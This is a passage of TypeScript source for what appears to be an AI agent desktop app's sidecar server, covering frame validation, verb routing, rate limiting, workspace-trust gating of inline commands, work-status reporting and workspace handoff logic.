      const reviews = readAutoModeReviews(getTranscriptPath())
        .filter(review => !toolUseIds || toolUseIds.has(review.toolUseId))
      for (const review of reviews.reverse()) {
        const event = this.prepareOutboundPayload(review, 'event', 'auto mode review replay')
        if (!event) continue
        const frame: ServerFrame = {
          kind: 'event', protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId, replay: true, event,
          ...(recoveredMessages ? { recovered: true } : {}),
          ...(recoveredMessages && connection.loadEarlierViewId !== null
            ? { recoveryViewId: connection.loadEarlierViewId } : {}),
        }
        const size = Buffer.byteLength(JSON.stringify(frame), 'utf8')
        if (++count > MAX_HISTORY_REPLAY_FRAMES || bytes + size > MAX_HISTORY_REPLAY_BYTES) {
          this.log(`[sidecar] auto mode review replay truncated: retained ${count - 1}/${reviews.length} events (${bytes} bytes)`)
          break
        }
        bytes += size
        this.send(connection, frame)
      }
    } catch (error) {
      this.log(`[sidecar] auto mode review replay failed: ${String(error)}`)
    }
  }

  removeConnection(connection: Connection): void {
    if (connection.closed) return
    connection.closed = true
    connection.decoder.reset()
    this.connections.delete(connection)
    if (this.recoveryPreparation?.connection === connection) { this.recoveryPreparation = null; this.publishHandoffState() }
    // CC-3: the last supervisor connection just dropped (e.g. a host crash left
    // this sidecar orphaned). Start the idle countdown; a reconnect within the
    // TTL cancels it again.
    if (this.connections.size === 0) {
      this.armIdleTimer()
    }
  }

  /** Feed a raw socket chunk for a given connection. */
  handleData(connection: Connection, chunk: Buffer): void {
    // Bun may deliver data after an outbound write failure or during the
    // wrapper's deferred close. A removed socket is no longer an authenticated
    // transport endpoint, so it must be inert before framing or dispatch.
    if (connection.closed || !this.connections.has(connection)) return
    const results = connection.decoder.push(chunk)
    for (const result of results) {
      if (result.kind === 'error') {
        this.sendError(connection, undefined, 'bad_request', result.reason, false)
        // A framing error is unrecoverable; close the connection.
        connection.socket.end()
        this.removeConnection(connection)
        return
      }

      const questionReply = (result.payload as { message?: { type?: unknown } } | null)?.message?.type === 'askUserQuestion.reply'
      const browserResult = this.isPendingBrowserResult(result.payload)
      if (!this.checkRate(connection, result.byteLength, questionReply, browserResult)) {
        this.rejectFrameWithSubmitAnswer(
          connection,
          result.payload,
          requestIdForRejectedFrame(result.payload),
          'bad_request',
          'Messages are arriving too quickly. Wait a moment and try again.',
          true,
        )
        continue
      }

      this.handleFrame(connection, result.payload, result.byteLength)
      // Parking/closure may happen synchronously inside dispatch. Stop only
      // the already-decoded tail of this batch; a separately delivered frame
      // still reaches the ordinary handler so correlated refusal semantics are
      // preserved while the socket remains present.
      if (
        this.closed ||
        this.parking ||
        connection.closed ||
        !this.connections.has(connection)
      ) {
        return
      }
    }
  }

  /** Tear down the controller + permission-context subscriptions. */
  close(): void {
    this.closed = true
    if (this.inlineCommandActive) {
      this.controller.abort('Session closed')
    }
    if (this.diagnosticsStartTimer) clearTimeout(this.diagnosticsStartTimer)
    this.diagnosticsStartTimer = null
    this.unsubscribeDiagnostics?.()
    this.unsubscribeDiagnostics = null
    this.diagnostics?.dispose()
    this.clearIdleTimer()
    this.clearTurnStallTimer()
    if (this.handoffStateTimer) clearTimeout(this.handoffStateTimer)
    this.handoffStateTimer = null
    this.unsubscribeHandoffStatus?.()
    this.unsubscribeHandoffStatus = null
    this.unsubscribe?.()
    this.unsubscribe = null
    this.unsubscribePermissionContext?.()
    this.unsubscribePermissionContext = null
    this.unsubscribeAgentConfigSnapshot?.()
    this.unsubscribeAgentConfigSnapshot = null
    this.unsubscribeGoalSnapshot?.()
    this.unsubscribeGoalSnapshot = null
    this.unsubscribeTasksSnapshot?.()
    this.unsubscribeTasksSnapshot = null
    this.unsubscribeWorkersSnapshot?.()
    this.unsubscribeWorkersSnapshot = null
    this.unsubscribeLeaseSnapshot?.()
    this.unsubscribeLeaseSnapshot = null
    this.unsubscribeRunControlsSnapshot?.()
    this.unsubscribeRunControlsSnapshot = null
    this.unsubscribeTaskNotificationQueue?.()
    this.lidWork?.dispose()
    this.unsubscribeTaskNotificationQueue = null
    // Release the single-slot lifecycle listener, but only if it is still OURS:
    // in a process that built a second server (the boundary tests do), clearing
    // unconditionally would take the signal away from the live one.
    if (commandLifecycleOwner === this) {
      setCommandLifecycleListener(null)
      commandLifecycleOwner = null
    }
    this.stagedPrompts.clear()
    this.recalledPrompts.clear()
    this.lateRecallDeliveries.clear()
    this.pendingPeerAnnouncements.clear()
    // Settle every in-flight host request rather than leaving its caller waiting
    // on a socket that is about to close, and clear the timers so a closed
    // server holds nothing (the boundary tests build several per process).
    for (const [requestId, pending] of this.pendingHostRequests) {
      clearTimeout(pending.timer)
      this.pendingHostRequests.delete(requestId)
      pending.settle({
        ok: false,
        error: { code: 'unavailable', message: 'the session is closing' },
      })
    }
    this.stopPanelTaskReaper?.()
    this.stopPanelTaskReaper = null
    for (const connection of this.connections) {
      connection.socket.end()
    }
    this.connections.clear()
  }

  /* --------------------------------------------------------------------- *
   * Inbound (client → engine): validate, then apply. Trust boundary here.
   * --------------------------------------------------------------------- */

  /**
   * Every app-owned inbound type → the handler that owns it. These are all
   * app-owned vocabulary validated by sidecar-LOCAL schemas: the engine's shared
   * `appClientMessageSchema` is deliberately NOT extended for any of them,
   * because the WS server shares that schema and must not silently start
   * accepting a frame it has no handler for (Phase-3 F3 owns any consolidation).
   * The four kinds NOT listed here — `app.submit`, `app.abort`,
   * `permission.response`, `app.ping` — are the engine-owned ones, and they
   * reach `appClientMessageSchema` by falling off the end of this table.
   *
   * Keyed by EXACT type, and that is not a tightening: `checkStrictKeys` runs
   * first and rejects any type outside its `allowedByType` map, so a
   * `settings.somethingElse` never reached a handler under the prefix tests this
   * replaced either. The verb arrays below are the same ones `protocol.ts`
   * exports and the ladder already tested against, so the table cannot drift
   * from the wire contract on its own.
   *
   * Order-independent by construction: `buildVerbRoutes` refuses a type claimed
   * twice, so `account.profileDeleted` no longer has to be tested BEFORE the
   * rest of the account family to keep its own handler.
   */
  private static readonly VERB_ROUTES: ReadonlyMap<string, VerbRoute> =
    buildVerbRoutes([
      // C2 — PERMISSION-BOUNDARY.md §3.
      [
        ['permission.setMode'],
        (server, connection, message) => server.handleSetMode(connection, message),
      ],
      [
        ['notification.planApprove'],
        (server, connection, message) => server.handlePlanApprove(connection, message),
      ],
      // IDLE-PARK (decisions/IDLE-PARK.md §2/§3). The gate + latch live in the
      // handler because only the sidecar knows the true turn/permission/task
      // state at the instant of park (main's frame-derived view can be stale by
      // one in-flight submit). Originated ONLY by main's policy driver — no
      // preload channel forwards it — but validated at the trust boundary
      // regardless.
      [['app.park'], (server, _connection, message) => server.handlePark(message)],
      [['lid.work'], (server, connection, message) => server.handleLidWork(connection, message)],
      [['work.status'], (server, connection, message) => server.handleWorkStatus(connection, message)],
      [['diagnostics.get'], server => {
        server.diagnosticsRequested = true
        server.scheduleDiagnostics()
      }],
      [
        ['inline-command.get', 'inline-command.start', 'inline-command.stop'],
        (server, connection, message) => server.handleInlineCommand(connection, message),
      ],
      // HOST-REQUEST-PLANE HR5 — the two MAIN-originated inbound kinds.
      // `host.result` settles one request this sidecar minted an id for;
      // `peer.deliver` is a message another session sent, routed by main. Both
      // are inbound at the trust boundary and are treated as such.
      [['workspace.handoff'], (server, connection, message) => { void server.handleWorkspaceHandoff(connection, message) }],
      [
        ['host.result'],
        (server, _connection, message) => server.handleHostResult(message),
      ],
      [
        ['peer.deliver'],
        (server, _connection, message) => server.handlePeerDeliver(message),
      ],
      // C5 (P4-20, ASK-USER-QUESTION-ANSWER.md) — resolved through the engine's
      // OWN `respondToPermissionRequest` allow path.
      [
        ['askUserQuestion.answer'],
        (server, connection, message) =>
          server.handleAskUserQuestionAnswer(connection, message),
      ],
      [['askUserQuestion.reply', 'askUserQuestion.dismiss'], (server, connection, message) => { void server.handleQuestionVerb(connection, message) }],
      // P4-5 account lifecycle verbs, dispatched to the engine's own account
      // machinery. Host-originated account invalidations are deliberately NOT
      // in `SESSION_ACCOUNT_VERB_TYPES` and have their own handler.
      [
        ['account.profileDeleted', 'account.profileSignedOut'],
        (server, connection, message) =>
          server.handleAccountProfileInvalidation(connection, message),
      ],
      [
        SESSION_ACCOUNT_VERB_TYPES,
        (server, connection, message) => server.handleAccountVerb(connection, message),
      ],
      // P4-13 RemoteSettings verbs, dispatched to the engine's own
      // bridge/direct-connect primitives.
      [
        REMOTE_VERB_TYPES,
        (server, connection, message) =>
          server.handleRemoteSettingsVerb(connection, message),
      ],
      // P4-19 settings WRITE verb, validated by the closed EDITABLE_SETTINGS
      // allowlist and applied through the engine's SettingsUpdater-under-lock.
      [
        SETTINGS_VERB_TYPES,
        (server, connection, message) => server.handleSettingsVerb(connection, message),
      ],
      // P4-15 workspace-trust accept verb, dispatched to the engine's OWN trust
      // persistence (`saveCurrentProjectConfig`).
      [
        WORKSPACE_TRUST_VERB_TYPES,
        (server, connection, message) =>
          server.handleWorkspaceTrustVerb(connection, message),
      ],
      // P4-8b task-control verbs, dispatched to the engine's own stop, dismiss,
      // or background machinery.
      [
        TASK_CONTROL_VERB_TYPES,
        (server, connection, message) => {
          void server.handleTaskControlVerb(connection, message)
        },
      ],
      // P4-24c composer run-control set verbs, dispatched to the engine's OWN
      // per-session setters (a live change, no respawn).
      [
        RUN_CONTROL_VERB_TYPES,
        (server, connection, message) => server.handleRunControlVerb(connection, message),
      ],
      // Queue controls, served from the engine's own command queue. Force-send
      // carries an engine-minted queued-prompt id; recall carries no target.
      [
        PROMPT_FORCE_VERB_TYPES,
        (server, connection, message) => server.handlePromptForce(connection, message),
      ],
      [
        PROMPT_RECALL_VERB_TYPES,
        (server, connection, message) => server.handlePromptRecall(connection, message),
      ],
      // The context-breakdown request takes no renderer input, so acceptance
      // decides only WHETHER to spend the analysis, never what it computes over.
      [
        CONTEXT_BREAKDOWN_VERB_TYPES,
        (server, _connection, message) => server.handleContextBreakdownRequest(message),
      ],
      // The load-earlier read verb (decisions/HISTORY-LOAD-EARLIER.md) carries
      // NO renderer-authored state beyond a correlation id, so acceptance
      // decides only WHETHER to spend a deeper read of THIS session's own
      // transcript, never which file is read or how much of it.
      [
        HISTORY_LOAD_EARLIER_VERB_TYPES,
        (server, connection, message) => {
          void server.handleHistoryLoadEarlier(connection, message)
        },
      ],
      // P4-6b session-action WRITE verbs, dispatched to the engine's own domain
      // operations. Membership rather than a broad `session.` prefix.
      [
        SESSION_ACTION_VERB_TYPES,
        (server, connection, message) =>
          server.handleSessionActionVerb(connection, message),
      ],
    ])

  private handleFrame(connection: Connection, payload: unknown, byteLength: number): void {
    // A renderer-minted request id is safe to echo back on a boundary refusal,
    // but only when it is already a bounded string. It never authorizes work;
    // it lets the renderer retire the pending click instead of leaving it stuck.
    const requestId = requestIdForRejectedFrame(payload)

    // Envelope check: protocol version + session addressing.
    if (
      typeof payload !== 'object' ||
      payload === null ||
      (payload as ClientFrame).protocolVersion !== PROTOCOL_VERSION
    ) {
      this.sendError(
        connection,
        requestId,
        'bad_request',
        'missing or wrong protocolVersion',
        false,
      )
      return
    }

    const frame = payload as Partial<ClientFrame>
    if (frame.sessionId !== this.sessionId) {
      // In P1-0 there is one sidecar per sessionId; a mismatched address is a
      // routing bug or a forged frame. Reject rather than act on it.
      this.sendError(
        connection,
        requestId,
        'bad_request',
        'sessionId does not address this sidecar',
        false,
      )
      return
    }

    const inbound = frame.message
    const imageSubmit = inbound?.type === 'app.submit' && isImageSubmitPrompt(inbound.prompt)
    const questionReply = inbound?.type === 'askUserQuestion.reply'
    const browserResult = this.isPendingBrowserResult(frame)
    if (byteLength > (browserResult ? MAX_BROWSER_RESULT_BYTES : questionReply ? MAX_QUESTION_REPLY_FRAME_BYTES : imageSubmit ? MAX_SUBMIT_FRAME_BYTES : MAX_FRAME_BYTES)) {
      this.rejectFrameWithSubmitAnswer(
        connection, payload, requestId, 'bad_request',
        'This request is too large to send.', false,
      )
      return
    }
    if (inbound?.type === 'app.submit') {
      // Keep non-prompt fields at the control bound. Use the original wire
      // length so whitespace and escaped image bytes cannot bypass accounting.
      const metadataBytes = byteLength - submitPromptSerializedBytes(inbound.prompt) + 2
      const problem = metadataBytes > MAX_FRAME_BYTES
        ? 'This request is too large to send.'
        : validateSubmitPromptBudget(inbound.prompt)
      if (problem) {
        this.rejectFrameWithSubmitAnswer(
          connection, payload, requestId, 'bad_request', problem, false,
        )
        return
      }
    }

    // F10 — strict allowlist. The reused Zod objects STRIP unknown keys rather
    // than reject them, so a frame like `{type:"app.ping", nonce, runCommand}`
    // would silently pass. The contract (SECURITY-MINIMUM §2, ".strict()",
    // "everything else rejected and logged") requires rejection. Enforce it with
    // an explicit key allowlist before the schema parse.
    const strictError = checkStrictKeys(frame.message)
    if (strictError) {
      this.log(`[sidecar] rejected frame with unexpected keys: ${strictError}`)
      // F20 — the rejection is total either way; only its REPORT differs. See
      // `isMainOriginatedMessage`: an internal frame's failure is answered to
      // main through the log, never to a reader through an error frame.
      if (!isMainOriginatedMessage(frame.message)) {
        this.rejectFrameWithSubmitAnswer(
          connection,
          payload,
          requestId,
          'bad_request',
          strictError,
          false,
        )
      }
      return
    }

    // App-owned inbound vocabulary routes through `VERB_ROUTES` (see its
    // declaration). `checkStrictKeys` above has already closed the vocabulary to
    // exact types, so an unrouted type here is one of the four engine-owned
    // kinds and falls through to the shared schema below.
    const messageType = (frame.message as { type?: unknown } | null | undefined)
      ?.type
    if (this.recoveryPreparation && !['workspace.handoff', 'app.ping', 'work.status', 'host.result', 'inline-command.get', 'diagnostics.get'].includes(messageType as string)) {
      this.rejectFrameWithSubmitAnswer(connection, payload, requestId, 'session_not_ready', 'Recovery is preparing this Chat. Your draft is kept.', true)
      return
    }
    const route =
      typeof messageType === 'string'
        ? SidecarServer.VERB_ROUTES.get(messageType)
        : undefined
    if (route) {
      route(this, connection, frame.message)
      return
    }

    // The message payload MUST pass the existing allowlist schema. Anything
    // else is dropped at the boundary (SECURITY-MINIMUM §2, R2 — validate at
    // the trust boundary, never trust the preload).
    const parsed = appClientMessageSchema.safeParse(frame.message)
    if (!parsed.success) {
      this.rejectFrameWithSubmitAnswer(
        connection,
        payload,
        undefined,
        'bad_request',
        parsed.error.issues[0]?.message ?? 'invalid message',
        false,
      )
      return
    }

    this.dispatch(connection, parsed.data, frame.message)
  }

  private handleWorkStatus(connection: Connection, raw: unknown): void {
    if (!isWorkStatusRequest(raw)) {
      this.log('[sidecar] rejected invalid work.status request')
      return
    }
    const request = raw
    let facts: ReturnType<NonNullable<SidecarTasksDomain['readUnfinishedWork']> > | undefined
    let permissionRequests: ReturnType<AppSessionController['getPendingPermissionRequests']>
    let queue: ReturnType<typeof getCommandQueueSnapshot>
    let stateAvailable = request.forGeneration === this.generation
    try {
      facts = stateAvailable ? this.tasks?.readUnfinishedWork() : undefined
      permissionRequests = this.controller.getPendingPermissionRequests()
      queue = getCommandQueueSnapshot()
      stateAvailable = stateAvailable && facts?.available === true
    } catch {
      stateAvailable = false
      facts = undefined
      permissionRequests = []
      queue = []
    }
    const queuedWork = queue.filter(command =>
      isDeliverableParentPrompt(command) || isDeliverableParentTaskNotification(command)).length
    const activeTurn = this.activeTurn || this.controller.isTurnActive() ||
      facts?.backgroundMainTurn === true
    const pendingContinuation = this.inlineCommandActive || this.handoffExecutionTask !== null ||
      this.conversationMutationInFlight || this.inFlightDurableWrites > 0
    const available = stateAvailable
    const hasUnfinishedWork = available && (
      activeTurn || pendingContinuation || (facts?.activeSubagents ?? 0) > 0 ||
      (facts?.activeBackgroundTasks ?? 0) > 0 || queuedWork > 0 || permissionRequests.length > 0
    )
    const cap = (count: number) => Math.min(count, WORK_STATUS_COUNT_LIMIT)
    const work: WorkStatusSummary = available
      ? {
          version: 1,
          available: true,
          hasUnfinishedWork,
          activeTurn: hasUnfinishedWork && activeTurn,
          pendingContinuation: hasUnfinishedWork && pendingContinuation,
          activeSubagents: hasUnfinishedWork ? cap(facts?.activeSubagents ?? 0) : 0,
          activeBackgroundTasks: hasUnfinishedWork ? cap(facts?.activeBackgroundTasks ?? 0) : 0,
          queuedWork: hasUnfinishedWork ? cap(queuedWork) : 0,
          waitingForApproval: hasUnfinishedWork &&
            (facts?.waitingForApproval === true || permissionRequests.length > 0),
        }
      : {
          version: 1, available: false, hasUnfinishedWork: false,
          activeTurn: false, pendingContinuation: false,
          activeSubagents: 0, activeBackgroundTasks: 0,
          queuedWork: 0, waitingForApproval: false,
        }
    this.send(connection, {
      kind: 'work.status',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      requestId: request.requestId,
      generation: this.generation,
      sequence: ++this.workStatusSequence,
      work,
    })
  }

  private sendInlineCommands(connection?: Connection): void {
    const frame: ServerFrame = {
      kind: 'inline-command.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      generation: this.generation,
      runs: this.inlineCommands.getRuns(),
      requests: this.inlineCommands.getRequests(),
    }
    if (connection) this.send(connection, frame)
    else this.broadcastToConnections(connection => this.send(connection, frame))
  }

  private handleInlineCommand(connection: Connection, raw: unknown): void {
    const message = this.parseVerbMessage(
      connection, raw, inlineCommandMessageSchema, 'Invalid Run request.',
    )
    if (!message) return
    if (message.type === 'inline-command.get') {
      this.sendInlineCommands(connection)
      return
    }
    if (message.generation !== this.generation) {
      this.sendError(connection, message.requestId, 'bad_request',
        'This command belongs to an earlier connection. Check its outcome before running it again.', false)
      this.sendInlineCommands(connection)
      return
    }
    if (message.type === 'inline-command.stop') {
      if (!this.controller.stopInlineCommand(message.runId)) {
        this.sendError(connection, message.requestId, 'bad_request', 'This command is no longer running.', false)
      }
      this.sendInlineCommands(connection)
      return
    }
    if (message.source.engineSessionId !== this.engineSessionId) {
      this.sendError(connection, message.requestId, 'bad_request', 'This code block belongs to another conversation.', false)
      return
    }
    // Accepted retries get state even while busy or after completion. A lost
    // acknowledgement must not turn into another command launch.
    if (this.inlineCommands.has(message.requestId)) {
      try {
        this.inlineCommands.admit(message.requestId, message.source)
        this.sendInlineCommands(connection)
      } catch (error) {
        this.sendError(connection, message.requestId, 'bad_request',
          error instanceof Error ? error.message : String(error), false)
      }
      return
    }
    if (this.manualCloseRequested || this.closed || this.parking || this.inlineCommandRunningRequest !== null ||
        this.conversationMutationInFlight || !this.controller.canStartInlineCommand() ||
        this.inFlightDurableWrites > 0) {
      this.sendError(connection, message.requestId, 'turn_already_running',
        'Wait for the current operation to finish before running this command.', true)
      return
    }
    if (this.workspaceTrust && this.workspaceTrust.getSnapshot()?.trusted !== true) {
      this.sendError(connection, message.requestId, 'unauthorized',
        'Accept the workspace trust prompt before running commands.', false)
      return
    }
    try {
      this.inlineCommands.admit(message.requestId, message.source)
    } catch (error) {
      this.sendError(connection, message.requestId, 'bad_request',
        error instanceof Error ? error.message : String(error), false)
      return
    }
    this.runControls?.lockProviderSwitches()
    this.inlineCommandPending++
    this.inlineCommandRunningRequest = message.requestId
    void this.controller.submitInlineCommand(message.source, run => {
      if (run.status !== 'running' && this.inlineCommandRunningRequest === message.requestId) {
        this.inlineCommandRunningRequest = null
      }
      this.inlineCommands.update(message.requestId, run)
      this.sendInlineCommands()
    }).catch(error => {
      this.inlineCommands.reject(message.requestId, error instanceof Error ? error.message : String(error))
      this.sendError(connection, message.requestId, 'internal_error',
        error instanceof Error ? error.message : String(error), false)
    }).finally(() => {
      this.inlineCommandPending--
      if (this.inlineCommandRunningRequest === message.requestId) this.inlineCommandRunningRequest = null
      this.invalidateContextBreakdown()
      this.publishActivity()
      this.publishHandoffReady()
      this.scheduleBoundaryDrain()
      this.scheduleDiagnostics()
      this.sendInlineCommands()
    })
    this.publishActivity()
  }

  private dispatch(
    connection: Connection,
    message: AppClientMessage,
    rawMessage: unknown,
  ): void {
    switch (message.type) {
      case 'app.ping':
        if (message.nonce.length > MAX_TEXT_FIELD_CHARS) {
          this.sendError(connection, undefined, 'bad_request', 'nonce too long', false)
          return
        }
        this.send(connection, {
          kind: 'pong',
          protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId,
          nonce: message.nonce,
        })
        return

      case 'app.abort':
        if ((message.reason?.length ?? 0) > MAX_TEXT_FIELD_CHARS) {
          this.sendError(
            connection,
            message.requestId,
            'bad_request',
            'abort reason too long',
            false,
          )
          return
        }
        const operationId = this.controller.getHandoffReservation()
        if (operationId) { this.requestHandoffCancellation(operationId); return }
        if (this.controller.getWorkspaceHandoffSnapshot()?.gate.mode === 'review') return
        this.controller.abort(message.reason)
        return

      case 'permission.response':
        this.handlePermissionResponse(connection, message, rawMessage)
        return

      case 'app.submit': {
        // The correlation id is read from the RAW message: the engine's shared
        // schema strips it (see `submitCorrelationSchema`). Fail closed on a
        // malformed one rather than run the turn with no way to answer it.
        const correlation = submitCorrelationSchema.safeParse(rawMessage)
        if (!correlation.success) {
          this.sendError(
            connection,
            message.requestId,
            'bad_request',
            correlation.error.issues[0]?.message ?? 'invalid submitId',
            false,
          )
          return
        }
        this.handleSubmit(connection, message, correlation.data.options?.submitId, correlation.data.options?.composer)
        return
      }
    }
  }

  /** True when the main parent queue has a desktop-deliverable worker result. */
  private hasQueuedParentTaskNotification(): boolean {
    return getCommandQueueSnapshot().some(isDeliverableParentTaskNotification)
  }

  /**
   * True when a prompt the user sent mid-turn is still queued. Its turn may
   * have ended without draining it, so it is owed one of its own.
   */
  private hasQueuedParentPrompt(): boolean {
    return getCommandQueueSnapshot().some(isDeliverableParentPrompt)
  }

  private countQueuedParentPrompts(): number {
    return getCommandQueueSnapshot().filter(isDeliverableParentPrompt).length
  }

  /**
   * Schedule rather than start immediately: queue signals are synchronous and
   * AppSessionController announces turn completion before its own finalizer has
   * cleared its abort controller. The sidecar turn finalizer is the safe edge.
   *
   * The awaiting-durable-acceptance latch is NOT checked here, only inside
   * `drainOneTaskNotification`: it holds back worker RESULTS specifically, and
   * every path out of a queued human prompt supplies the durable boundary it is
   * waiting for. Either the running turn consumed the prompt (so that turn
   * persisted it), or it did not and `drainQueuedPrompts` below starts a human
   * turn for it right here, ahead of any worker result.
   */
  private scheduleBoundaryDrain(): void {
    if (this.closed) return
    if (this.taskNotificationDrainScheduled) return
    this.taskNotificationDrainScheduled = true
    queueMicrotask(() => {
      this.taskNotificationDrainScheduled = false
      if (this.closed) return
      // A user prompt outranks a worker result, the same way the engine's own
      // queue orders 'next' ahead of 'later'.
      if (this.forcedReconciliationPromptIds.size > 0 && this.drainQueuedPrompts(true)) return
      if (this.drainQueuedPrompts()) return
      this.drainOneTaskNotification()
      this.scheduleDiagnostics()
    })
  }

  private scheduleDiagnostics(): void {
    if (!this.diagnosticsRequested || !this.diagnostics || this.diagnosticsStarted || this.closed || this.diagnosticsStartTimer || this.connections.size === 0) return
    // A task, not a microtask: queued input and turn finalizers get first
    // refusal. Readiness is neither attachment nor continuation settlement.
    this.diagnosticsStartTimer = setTimeout(() => {
      this.diagnosticsStartTimer = null
      if (this.closed || this.parking || this.connections.size === 0 || this.activeTurn ||
          this.controller.isTurnActive() || this.inlineCommandActive || this.handoffExecutionTask ||
          this.hasQueuedParentPrompt() || this.hasQueuedParentTaskNotification()) return
      const handoff = this.controller.getWorkspaceHandoffSnapshot()
      if (handoff && (handoff.gate.mode === 'held' || handoff.execution !== 'terminal' || handoff.record.kind !== 'valid' ||
          !handoff.record.record.terminal)) return
      if (!handoff && this.controller.getHandoffReservation()) return
      this.diagnosticsStarted = true
      this.diagnostics?.start()
    }, 0)
  }

  /**
   * The fallback half of the mid-turn queue. A prompt queued into a running turn
   * is normally drained BY that turn (`src/query.ts:1636-1645`), but a turn that
   * ends without another tool round never reaches that drain, so the prompt is
   * still sitting there. Start a turn for it, exactly as the terminal REPL's
   * between-turn processor does (`src/hooks/useQueueProcessor.ts:48-60`).
   *
   * Returns true when a turn was started, so the caller knows not to also start
   * a task-notification turn on the same boundary.
   */
  reserveWorkspaceHandoff(operationId: string): boolean {
    if (!canPersistHandoffTranscript() || !this.controller.isTurnActive() || this.parking || this.inlineCommandActive || this.conversationMutationInFlight ||
        this.hasQueuedParentPrompt() || this.hasQueuedParentTaskNotification() ||
        this.controller.getPendingPermissionRequests().length > 0 || this.tasks?.hasLiveWork() ||
        this.inFlightDurableWrites > 0) return false
    try {
      this.controller.reserveHandoff(operationId)
      this.sourceHandoffOperation = operationId
      return true
    } catch { return false }
  }

  /** Only an authenticated, exact-operation cancellation receipt may authorize
   * settlement without a host jump ledger. A timeout alone leaves the hold. */
  cancelUnacceptedWorkspaceHandoff(operationId: string): void {
    if (this.controller.getHandoffReservation() !== operationId) return
    this.unacceptedHandoffOperation = operationId
    queueMicrotask(() => this.publishHandoffReady())
  }

  private requestHandoffCancellation(operationId: string): void {
    void this.requestHost('workspace.cancel', { operationId }).then(result => {
      if (result.ok && result.value.operationId === operationId && result.value.status === 'not_accepted') this.cancelUnacceptedWorkspaceHandoff(operationId)
      if (!result.ok) this.handoffCancellationSent = false
    })
  }

  private recoverySnapshot(): WorkspaceHandoffSnapshot | null {
    const status = this.controller.getWorkspaceHandoffSnapshot()
    return status ? { ...status, recoveryId: this.recoveryPreparation?.recoveryId ?? null } : null
  }

  private recoveryBlocker(): WorkspaceHandoffReason | undefined {
    if (this.activeTurn || this.controller.isTurnActive() || this.inlineCommandActive || this.handoffExecutionTask ||
        this.controller.isInlineCommandActive() || this.unacceptedHandoffSettlement) return 'active_work'
    if (this.controller.getPendingPermissionRequests().length) return 'pending_permissions'
    if (this.tasks?.readUnfinishedWork().available !== true) return 'effects_unavailable'
    if (this.tasks.hasLiveWork()) return 'live_tasks'
    if (this.hasQueuedParentPrompt() || this.hasQueuedParentTaskNotification() || this.stagedPrompts.size || this.pendingPeerAnnouncements.size) return 'queued_input'
    if (this.controller.hasUnresolvedToolEffects()) return 'pending_receipts'
    if (this.inFlightDurableWrites || this.questionWritesInFlight || this.conversationMutationInFlight ||
        this.pendingHostRequests.size || this.closeCancelledManualCommands.size) return 'pending_writes'
    // An abandoned Close still fences input. Explicit recovery can verify and
    // replace this process once its effects and durable input writes settle.
    if (this.parking || !this.isParkGateOpen()) return 'unresolved_effects'
    return undefined
  }

  private publishHandoffState(connection?: Connection): void {
    const status = this.recoverySnapshot()
    if (!status) return
    const now = Date.now()
    if (now - this.handoffStateWindow >= HANDOFF_STATE_WINDOW_MS) { this.handoffStateWindow = now; this.handoffStateCount = 0 }
    if (this.handoffStateCount >= MAX_HANDOFF_STATES_PER_WINDOW) {
      if (!this.handoffStateTimer) this.handoffStateTimer = setTimeout(() => {
        this.handoffStateTimer = null
        if (!this.closed) this.publishHandoffState()
      }, Math.max(1, HANDOFF_STATE_WINDOW_MS - (now - this.handoffStateWindow)))
      return
    }
    this.handoffStateCount++
    const frame = { kind: 'workspace.handoff.state' as const, protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId, operationId: status.operationId, status }
    if (connection) this.send(connection, frame)
    else this.broadcastToConnections(client => this.send(client, frame))
  }

  private publishUserHandoffAdmission(): void { this.publishHandoffState() }

  private publishHandoffReady(): void {
    if (this.closed || this.inlineCommandActive) return
    if (this.unacceptedHandoffOperation) {
      if (this.activeTurn || this.controller.isTurnActive() || this.unacceptedHandoffSettlement) return
      const operationId = this.unacceptedHandoffOperation
      if (this.controller.getHandoffReservation() !== operationId) { this.unacceptedHandoffOperation = null; return }
      this.unacceptedHandoffSettlement = true
      this.inFlightDurableWrites++
      void this.controller.settleHandoff(operationId, 'cancelled').then(() => {
        this.unacceptedHandoffOperation = null
      }, () => this.log('[sidecar] workspace cancellation outcome could not be saved')).finally(() => {
        this.inFlightDurableWrites--
        this.unacceptedHandoffSettlement = false
      })
      return
    }
    const boundary = this.handoffResult
    if (!boundary && !this.activeTurn && !this.controller.isTurnActive()) {
      const operationId = this.controller.getHandoffReservation()
      // A restored destination hold has no source boundary in this process.
      // Only a locally reserved source turn can have failed to produce one.
      if (operationId && operationId === this.sourceHandoffOperation && !this.handoffCancellationSent) {
        this.handoffCancellationSent = true
        this.requestHandoffCancellation(operationId)
      }
      return
    }
    if (!boundary || this.handoffReadySent || this.activeTurn || this.controller.isTurnActive() ||
        this.controller.getHandoffReservation() !== boundary.operationId) return
    this.handoffReadySent = true
    void this.requestHost('workspace.ready', { operationId: boundary.operationId,
      tipUuid: boundary.tipUuid, toolUseId: boundary.toolUseId }).then(result => {
      if (!result.ok) this.requestHandoffCancellation(boundary.operationId)
    })
  }

  private async handleWorkspaceHandoff(connection: Connection, raw: unknown): Promise<void> {
    if (Buffer.byteLength(JSON.stringify(raw)) > MAX_HANDOFF_STATE_BYTES) { this.log('[sidecar] rejected oversized workspace handoff control'); return }
    const parsed = workspaceHandoffSchema().safeParse(raw)
    if (!parsed.success) { this.log('[sidecar] rejected workspace handoff control'); return }
    const message: WorkspaceHandoffMessage = parsed.data
    let disposition: WorkspaceHandoffDisposition = 'refused'
    let reason: WorkspaceHandoffReason | undefined = 'invalid_state'
    let status: WorkspaceHandoffSnapshot | undefined
    try {
      if (message.forGeneration !== this.generation) { reason = 'wrong_generation'; throw new Error() }
      if (message.action === 'cancel_recovery') {
        const preparation = this.recoveryPreparation
        if (preparation && (preparation.operationId !== message.operationId || preparation.recoveryId !== message.recoveryId || preparation.connection !== connection)) throw new Error()
        this.recoveryPreparation = null
        const current = this.recoverySnapshot()
        this.publishHandoffState()
        this.send(connection, { kind: 'workspace.handoff.result', protocolVersion: PROTOCOL_VERSION,
          sessionId: this.sessionId, requestId: message.requestId, operationId: message.operationId,
          action: message.action, disposition: preparation ? 'accepted' : 'already_applied',
          ...(current?.operationId === message.operationId ? { status: current } : {}) })
        return
      }
      const saved = readWorkspaceJump(this.sessionId)
      if (!saved || saved.engineSessionId !== this.engineSessionId || saved.operationId !== message.operationId) {
        reason = 'wrong_identity'; throw new Error()
      }
